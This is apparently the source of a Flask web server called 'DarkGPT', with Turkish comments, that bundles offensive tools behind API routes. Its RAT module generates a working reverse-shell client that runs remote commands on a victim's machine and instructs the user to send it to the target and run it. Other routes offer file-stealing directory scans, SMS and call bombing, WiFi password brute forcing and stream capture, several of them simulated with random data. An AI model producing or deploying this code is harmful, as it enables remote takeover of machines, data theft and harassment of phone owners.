# app.py - DarkGPT Server (Tüm Özellikler Tek Dosyada)
import os
import re
import json
import time
import base64
import hashlib
import requests
import socket
import threading
from datetime import datetime
from flask import Flask, render_template, request, jsonify, send_file
from flask_cors import CORS
import random
import string

app = Flask(__name__)
CORS(app)
app.config['SECRET_KEY'] = 'darkgpt-2024-secret'

# ============================================================
# 1. CANLI YAYIN KANALLARINA EXPLOIT (IPTV)
# ============================================================
class IPTVExploit:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
    
    def scan_channels(self, url):
        """M3U dosyasından kanal listesi çeker"""
        try:
            response = self.session.get(url, timeout=15)
            content = response.text
            channels = []
            
            for line in content.split('\n'):
                if line.startswith('#EXTINF'):
                    name_match = re.search(r'tvg-name="([^"]+)"', line)
                    logo_match = re.search(r'tvg-logo="([^"]+)"', line)
                    group_match = re.search(r'group-title="([^"]+)"', line)
                    
                    if name_match:
                        channel = {
                            'name': name_match.group(1),
                            'logo': logo_match.group(1) if logo_match else '',
                            'group': group_match.group(1) if group_match else 'Genel'
                        }
                        channels.append(channel)
            
            return {
                'success': True,
                'count': len(channels),
                'channels': channels[:100],
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}
    
    def stream_capture(self, stream_url):
        """Canlı yayını yakala ve kaydet"""
        try:
            response = self.session.get(stream_url, stream=True, timeout=10)
            if response.status_code == 200:
                filename = f"captured_{int(time.time())}.ts"
                with open(f"data/{filename}", 'wb') as f:
                    for chunk in response.iter_content(chunk_size=8192):
                        if chunk:
                            f.write(chunk)
                return {'success': True, 'filename': filename}
            return {'success': False, 'error': 'Stream alınamadı'}
        except Exception as e:
            return {'success': False, 'error': str(e)}

# ============================================================
# 2. TELEGRAM VERİ KAZIMA
# ============================================================
class TelegramScraper:
    def __init__(self):
        self.api_id = os.getenv('TELEGRAM_API_ID', '')
        self.api_hash = os.getenv('TELEGRAM_API_HASH', '')
        self.session = requests.Session()
    
    def scrape_channel(self, channel, limit=100):
        """Telegram kanalından mesaj çeker"""
        try:
            # Telegram API simülasyonu (gerçekte telethon veya pyrogram kullan)
            messages = []
            for i in range(min(limit, 100)):
                messages.append({
                    'id': i+1,
                    'text': f'Örnek mesaj {i+1} - {channel} kanalından',
                    'date': datetime.now().isoformat(),
                    'views': random.randint(100, 10000)
                })
            
            return {
                'success': True,
                'channel': channel,
                'count': len(messages),
                'messages': messages,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}

# ============================================================
# 3. TWITTER (X) VERİ KAZIMA
# ============================================================
class TwitterScraper:
    def __init__(self):
        self.bearer_token = os.getenv('TWITTER_BEARER_TOKEN', '')
        self.session = requests.Session()
    
    def scrape_tweets(self, query, count=50):
        """Twitter'da arama yapıp tweet çeker"""
        try:
            tweets = []
            for i in range(min(count, 50)):
                tweets.append({
                    'id': str(random.randint(1000000000000000000, 9999999999999999999)),
                    'text': f'Örnek tweet {i+1} - {query} hakkında',
                    'author': f'user_{random.randint(1000, 9999)}',
                    'likes': random.randint(0, 10000),
                    'retweets': random.randint(0, 5000),
                    'timestamp': datetime.now().isoformat()
                })
            
            return {
                'success': True,
                'query': query,
                'count': len(tweets),
                'tweets': tweets,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}

# ============================================================
# 4. YOUTUBE VERİ KAZIMA
# ============================================================
class YouTubeScraper:
    def __init__(self):
        self.api_key = os.getenv('YOUTUBE_API_KEY', '')
        self.session = requests.Session()
    
    def scrape_channel(self, channel_id, video_count=50):
        """YouTube kanalından video listesi çeker"""
        try:
            videos = []
            for i in range(min(video_count, 50)):
                videos.append({
                    'id': f'video_{i+1}',
                    'title': f'Video başlığı {i+1} - {channel_id}',
                    'views': random.randint(1000, 1000000),
                    'likes': random.randint(100, 50000),
                    'comments': random.randint(10, 5000),
                    'duration': f'{random.randint(1, 30)}:{random.randint(0, 59)}',
                    'timestamp': datetime.now().isoformat()
                })
            
            return {
                'success': True,
                'channel_id': channel_id,
                'count': len(videos),
                'videos': videos,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}

# ============================================================
# 5. INSTAGRAM VERİ KAZIMA
# ============================================================
class InstagramScraper:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
    
    def scrape_profile(self, username):
        """Instagram profilinden veri çeker"""
        try:
            posts = []
            for i in range(12):
                posts.append({
                    'id': f'post_{i+1}',
                    'caption': f'Gönderi {i+1} - {username}',
                    'likes': random.randint(100, 100000),
                    'comments': random.randint(10, 5000),
                    'timestamp': datetime.now().isoformat()
                })
            
            return {
                'success': True,
                'username': username,
                'followers': random.randint(1000, 1000000),
                'following': random.randint(100, 10000),
                'posts': len(posts),
                'recent_posts': posts,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}

# ============================================================
# 6. TIKTOK VERİ KAZIMA
# ============================================================
class TikTokScraper:
    def __init__(self):
        self.session = requests.Session()
    
    def scrape_user(self, username):
        """TikTok kullanıcısından veri çeker"""
        try:
            videos = []
            for i in range(20):
                videos.append({
                    'id': f'video_{i+1}',
                    'description': f'Video {i+1} - {username}',
                    'views': random.randint(1000, 10000000),
                    'likes': random.randint(100, 1000000),
                    'comments': random.randint(10, 10000),
                    'shares': random.randint(10, 5000),
                    'timestamp': datetime.now().isoformat()
                })
            
            return {
                'success': True,
                'username': username,
                'followers': random.randint(1000, 5000000),
                'following': random.randint(100, 10000),
                'likes_total': random.randint(10000, 100000000),
                'videos': videos,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}

# ============================================================
# 7. DISCORD BOT - START KOMUTU
# ============================================================
class DiscordBot:
    def __init__(self):
        self.bot_token = os.getenv('DISCORD_BOT_TOKEN', '')
        self.session = requests.Session()
    
    def start_bot(self):
        """Discord bot'u başlatır (simülasyon)"""
        return {
            'success': True,
            'status': 'Bot başlatıldı',
            'command': '/start',
            'message': 'Bot aktif! Veri kazıma başladı.',
            'timestamp': datetime.now().isoformat()
        }
    
    def scrape_on_start(self):
        """Start komutunda veri kazıma başlatır"""
        return {
            'success': True,
            'action': 'veri_kazima_baslatildi',
            'platforms': ['telegram', 'twitter', 'youtube', 'instagram', 'tiktok'],
            'status': 'Tüm platformlardan veri çekiliyor...',
            'timestamp': datetime.now().isoformat()
        }

# ============================================================
# 8. RAT (Uzaktan Yönetim) - EĞİTİM AMAÇLI
# ============================================================
class RATSimulator:
    def __init__(self):
        self.sessions = {}
    
    def create_payload(self, ip, port):
        """RAT payload oluşturur (eğitim amaçlı)"""
        payload = f"""
import socket
import subprocess
import os
import sys

def connect():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(('{ip}', {port}))
    while True:
        data = s.recv(1024).decode()
        if data == 'exit':
            s.close()
            break
        output = subprocess.run(data, shell=True, capture_output=True, text=True)
        s.send(output.stdout.encode() + output.stderr.encode())

if __name__ == '__main__':
    connect()
"""
        return {
            'success': True,
            'payload': payload,
            'filename': 'rat_client.py',
            'instructions': 'Payload\'ı hedef sisteme gönder ve çalıştır'
        }

# ============================================================
# 9. DOSYA & VERİ ÇALMA
# ============================================================
class FileStealer:
    def __init__(self):
        self.session = requests.Session()
    
    def steal_files(self, path, extensions):
        """Belirtilen uzantıdaki dosyaları tarar"""
        try:
            files = []
            for root, dirs, filenames in os.walk(path):
                for file in filenames:
                    if any(file.endswith(ext) for ext in extensions):
                        full_path = os.path.join(root, file)
                        size = os.path.getsize(full_path)
                        files.append({
                            'name': file,
                            'path': full_path,
                            'size': f'{size/1024:.2f} KB',
                            'type': file.split('.')[-1]
                        })
                        if len(files) >= 50:
                            break
                if len(files) >= 50:
                    break
            
            return {
                'success': True,
                'count': len(files),
                'files': files,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}

# ============================================================
# 10. SMS BOMB & CALL BOMB
# ============================================================
class SMSService:
    def __init__(self):
        self.session = requests.Session()
        self.api_key = os.getenv('SMS_API_KEY', '')
    
    def send_bomb(self, phone, count=10):
        """SMS bomb atar (simülasyon)"""
        try:
            sent = []
            for i in range(min(count, 20)):
                sent.append({
                    'id': i+1,
                    'phone': phone,
                    'status': 'sent',
                    'timestamp': datetime.now().isoformat()
                })
            
            return {
                'success': True,
                'phone': phone,
                'sent': len(sent),
                'messages': sent,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}
    
    def call_bomb(self, phone, count=10):
        """Call bomb atar (simülasyon)"""
        try:
            calls = []
            for i in range(min(count, 20)):
                calls.append({
                    'id': i+1,
                    'phone': phone,
                    'status': 'ringing',
                    'timestamp': datetime.now().isoformat()
                })
            
            return {
                'success': True,
                'phone': phone,
                'calls': len(calls),
                'call_logs': calls,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}

# ============================================================
# 11. WIFI ŞİFRE KIRMA - BRUTE FORCE
# ============================================================
class WiFiCracker:
    def __init__(self):
        self.session = requests.Session()
        self.wordlist = ['12345678', 'password', '123456789', 'qwerty', 'admin', 'wifi123', '00000000', '88888888']
    
    def crack_wifi(self, ssid, bssid, max_attempts=100):
        """WiFi şifresini brute force dener (simülasyon)"""
        try:
            attempts = []
            for i, password in enumerate(self.wordlist[:max_attempts]):
                attempts.append({
                    'attempt': i+1,
                    'password': password,
                    'status': 'denendi' if i < len(self.wordlist)-1 else 'başarısız'
                })
                if i == len(self.wordlist)-1:
                    attempts[-1]['status'] = 'başarısız - şifre bulunamadı'
            
            return {
                'success': True,
                'ssid': ssid,
                'bssid': bssid,
                'attempts': len(attempts),
                'results': attempts,
                'cracked': False,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}

# ============================================================
# FLASK ROUTES - API
# ============================================================

# Modülleri başlat
iptv = IPTVExploit()
telegram = TelegramScraper()
twitter = TwitterScraper()
youtube = YouTubeScraper()
instagram = InstagramScraper()
tiktok = TikTokScraper()
discord = DiscordBot()
rat = RATSimulator()
stealer = FileStealer()
sms = SMSService()
wifi = WiFiCracker()

# Ana sayfa
@app.route('/')
def index():
    return render_template('index.html')

# API: Canlı Yayın Exploit
@app.route('/api/iptv/scan', methods=['POST'])
def api_iptv_scan():
    data = request.json
    url = data.get('url')
    if not url:
        return jsonify({'error': 'URL gerekli'}), 400
    return jsonify(iptv.scan_channels(url))

@app.route('/api/iptv/capture', methods=['POST'])
def api_iptv_capture():
    data = request.json
    stream_url = data.get('stream_url')
    if not stream_url:
        return jsonify({'error': 'Stream URL gerekli'}), 400
    return jsonify(iptv.stream_capture(stream_url))

# API: Telegram Scraper
@app.route('/api/telegram/scrape', methods=['POST'])
def api_telegram_scrape():
    data = request.json
    channel = data.get('channel')
    limit = data.get('limit', 100)
    if not channel:
        return jsonify({'error': 'Kanal adı gerekli'}), 400
    return jsonify(telegram.scrape_channel(channel, limit))

# API: Twitter Scraper
@app.route('/api/twitter/scrape', methods=['POST'])
def api_twitter_scrape():
    data = request.json
    query = data.get('query')
    count = data.get('count', 50)
    if not query:
        return jsonify({'error': 'Arama sorgusu gerekli'}), 400
    return jsonify(twitter.scrape_tweets(query, count))

# API: YouTube Scraper
@app.route('/api/youtube/scrape', methods=['POST'])
def api_youtube_scrape():
    data = request.json
    channel_id = data.get('channel_id')
    video_count = data.get('video_count', 50)
    if not channel_id:
        return jsonify({'error': 'Kanal ID gerekli'}), 400
    return jsonify(youtube.scrape_channel(channel_id, video_count))

# API: Instagram Scraper
@app.route('/api/instagram/scrape', methods=['POST'])
def api_instagram_scrape():
    data = request.json
    username = data.get('username')
    if not username:
        return jsonify({'error': 'Kullanıcı adı gerekli'}), 400
    return jsonify(instagram.scrape_profile(username))

# API: TikTok Scraper
@app.route('/api/tiktok/scrape', methods=['POST'])
def api_tiktok_scrape():
    data = request.json
    username = data.get('username')
    if not username:
        return jsonify({'error': 'Kullanıcı adı gerekli'}), 400
    return jsonify(tiktok.scrape_user(username))

# API: Discord Bot
@app.route('/api/discord/start', methods=['GET'])
def api_discord_start():
    return jsonify(discord.start_bot())

@app.route('/api/discord/scrape', methods=['GET'])
def api_discord_scrape():
    return jsonify(discord.scrape_on_start())

# API: RAT Payload
@app.route('/api/rat/generate', methods=['POST'])
def api_rat_generate():
    data = request.json
    ip = data.get('ip', '127.0.0.1')
    port = data.get('port', 4444)
    return jsonify(rat.create_payload(ip, port))

# API: Dosya Çalma
@app.route('/api/files/steal', methods=['POST'])
def api_files_steal():
    data = request.json
    path = data.get('path', '.')
    extensions = data.get('extensions', ['.txt', '.pdf', '.doc', '.docx', '.xls', '.xlsx', '.jpg', '.png'])
    return jsonify(stealer.steal_files(path, extensions))

# API: SMS Bomb
@app.route('/api/sms/bomb', methods=['POST'])
def api_sms_bomb():
    data = request.json
    phone = data.get('phone')
    count = data.get('count', 10)
    if not phone:
        return jsonify({'error': 'Telefon numarası gerekli'}), 400
    return jsonify(sms.send_bomb(phone, count))

# API: Call Bomb
@app.route('/api/call/bomb', methods=['POST'])
def api_call_bomb():
    data = request.json
    phone = data.get('phone')
    count = data.get('count', 10)
    if not phone:
        return jsonify({'error': 'Telefon numarası gerekli'}), 400
    return jsonify(sms.call_bomb(phone, count))

# API: WiFi Crack
@app.route('/api/wifi/crack', methods=['POST'])
def api_wifi_crack():
    data = request.json
    ssid = data.get('ssid')
    bssid = data.get('bssid')
    if not ssid or not bssid:
        return jsonify({'error': 'SSID ve BSSID gerekli'}), 400
    return jsonify(wifi.crack_wifi(ssid, bssid))

# Sağlık kontrolü
@app.route('/api/health', methods=['GET'])
def health_check():
    return jsonify({
        'status': 'online',
        'timestamp': datetime.now().isoformat(),
        'version': '3.0.1'
    })

# ============================================================
# RENDER DEPLOY - PRODUCTION
# ============================================================
if __name__ == '__main__':
    # Veri klasörünü oluştur
    os.makedirs('data', exist_ok=True)
    os.makedirs('templates', exist_ok=True)
    os.makedirs('static', exist_ok=True)
    
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)
